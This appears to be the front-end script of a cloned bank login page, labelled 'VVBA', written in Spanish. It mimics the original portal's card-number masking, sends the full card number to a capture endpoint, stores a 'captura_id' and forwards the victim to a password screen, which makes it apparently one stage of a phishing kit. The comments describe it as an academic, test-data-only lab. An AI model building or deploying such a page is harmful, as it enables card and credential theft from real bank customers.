// Pantalla 1 (Acceso) - captura del número de tarjeta.
// Replica el comportamiento del portal original:
//  - Al escribir, enmascara con '*' los dígitos anteriores y muestra el
//    recién tecleado; a partir del dígito 13 deja visibles los últimos 4.
//  - El valor REAL se conserva internamente y es el que se envía/guarda.
//  - El botón solo valida que el campo no esté vacío y que tenga los 16
//    dígitos completos; no valida el contenido.
// Proyecto académico VVBA. Solo datos de prueba, entorno aislado.

const form   = document.getElementById('formAcceso');
const input  = document.getElementById('tempCuenta');
const group  = document.getElementById('groupTarjeta');
const msg    = document.getElementById('txtMsg');
const toggle = document.getElementById('icon_pass');

const LONGITUD = 16;     // longitud completa del número de tarjeta
let real = '';           // valor real tecleado (solo dígitos)
let revelado = false;    // estado del "ojo"

// Representación mostrada en el campo.
function enmascararTecleo(valor) {
  const n = valor.length;
  if (n === 0) return '';
  const estrellas = Math.min(n - 1, 12);         // máximo 12 asteriscos
  return '*'.repeat(estrellas) + valor.slice(estrellas);
}

function render() {
  input.value = revelado ? real : enmascararTecleo(real);
  group.classList.toggle('filled', real.length > 0);
  // mantener el cursor al final
  const pos = input.value.length;
  input.setSelectionRange(pos, pos);
}

// Controlamos nosotros la edición para poder enmascarar sin perder el valor real.
input.addEventListener('beforeinput', (e) => {
  const tipo = e.inputType;

  if (tipo === 'insertText' || tipo === 'insertFromPaste') {
    e.preventDefault();
    const digitos = (e.data || '').replace(/\D/g, '');
    real = (real + digitos).slice(0, LONGITUD);
    msg.classList.remove('show');
    render();
  } else if (tipo === 'deleteContentBackward' || tipo === 'deleteContentForward' || tipo === 'deleteByCut') {
    e.preventDefault();
    real = real.slice(0, -1);
    msg.classList.remove('show');
    render();
  }
});

// Respaldo para navegadores que no disparan bien beforeinput.
input.addEventListener('input', () => {
  const soloDigitos = input.value.replace(/\D/g, '');
  if (revelado) { real = soloDigitos.slice(0, LONGITUD); }
  render();
});

// "Ojo": muestra u oculta el número real.
toggle.addEventListener('click', () => {
  revelado = !revelado;
  render();
  input.focus();
});

form.addEventListener('submit', async (e) => {
  e.preventDefault();

  // Única validación (como el original): no vacío y longitud completa.
  if (real.length === 0 || real.length !== LONGITUD) {
    msg.classList.add('show');
    return;
  }

  try {
    const res = await fetch('/api/acceso', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ numero_tarjeta: real })
    });
    const data = await res.json();

    if (data.ok) {
      // Pasamos el id y el valor enmascarado a la pantalla 2 (autollenado).
      sessionStorage.setItem('captura_id', data.id);
      sessionStorage.setItem('tarjeta_masked', data.enmascarado);
      window.location.href = 'password.html';
    } else {
      msg.classList.add('show');
    }
  } catch (err) {
    console.error('Error de red (laboratorio):', err);
    msg.classList.add('show');
  }
});
